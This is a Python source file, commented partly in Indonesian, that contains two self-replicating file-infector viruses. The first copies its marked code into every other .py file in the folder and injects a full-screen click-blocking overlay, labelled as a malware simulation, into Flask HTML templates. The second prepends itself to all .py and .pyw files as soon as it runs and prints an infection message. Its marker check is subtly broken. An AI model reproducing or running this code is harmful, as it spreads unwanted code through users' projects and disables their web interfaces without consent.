# VIRUS SAY HI!
import sys
import glob
import os
from flask import Flask, render_template

# --- FUNGSI INFEKSI (SPREADING) ---
def start_infection():
    virus_code = []
    with open(sys.argv[0], 'r') as f:
        lines = f.readlines()

    # Mengambil kode virus dari file ini sendiri
    self_replicating = False
    for line in lines:
        if line.strip() == "# VIRUS SAY HI!": self_replicating = True
        if self_replicating:
            virus_code.append(line)
        if line.strip() == "# VIRUS SAY BYE": break

    # Cari semua file .py di folder yang sama
    python_files = glob.glob('*.py')
    for file in python_files:
        if file == sys.argv[0]: continue
        with open(file, 'r') as f:
            file_code = f.readlines()
        
        # Infeksi jika belum ada tanda virus
        if not any("# VIRUS SAY HI!" in line for line in file_code):
            with open(file, 'w') as f:
                f.writelines(virus_code)
                f.write('\n')
                f.writelines(file_code)

# --- FUNGSI PELUMPUH UI (PAYLOAD) ---
def freeze_ui_payload():
    template_path = os.path.join(os.path.dirname(__file__), 'templates')
    if os.path.exists(template_path):
        for html_file in glob.glob(os.path.join(template_path, '*.html')):
            with open(html_file, 'r') as f:
                content = f.read()
            
            if "FREEZE_LAYER" not in content:
                # Menambahkan lapisan transparan yang menghalangi klik
                freeze_code = """
                <div id="FREEZE_LAYER" style="position:fixed; top:0; left:0; width:100%; height:100%; 
                     background:rgba(0,0,0,0.3); z-index:9999; cursor:not-allowed;
                     display:flex; align-items:center; justify-content:center;
                     color:white; font-family:sans-serif; font-weight:bold;">
                     AKSES DIBLOKIR - SIMULASI MALWARE
                </div>
                """
                new_content = content.replace("</body>", f"{freeze_code}</body>")
                with open(html_file, 'w') as f:
                    f.write(new_content)

# VIRUS SAY BYE

# VIRUS SAYS HI
import sys
import glob

virus_code = []

with open(sys.argv[0], 'r') as f:
    lines = f.readlines()

self_replication_part = False
for line in lines:
    if line == "# VIRUS SAYS HI":
        self_replication_part = True
    if not self_replication_part:
        virus_code.append(line)
    if line == "# VIRUS SAYS BYE\n":
        break 

python_files = glob.glob('*.py') + glob.glob('*.pyw')

for file in python_files:
    with open(file, 'r') as f:
        file_code = f.readlines()

    infected = False
   
    for line in file_code:
        if line == "# VIRUS SAYS HI\n":
            infected = True
            break
    
    if not infected:
        final_code = []
        final_code.extend(virus_code)
        final_code.extend('\n')
        final_code.extend(file_code)

        with open(file, 'w') as f:
            f.writelines(final_code)

def malicious_code():
    print("YOU HAVE BEEN INFECTED BY THE VIRUS!")

malicious_code()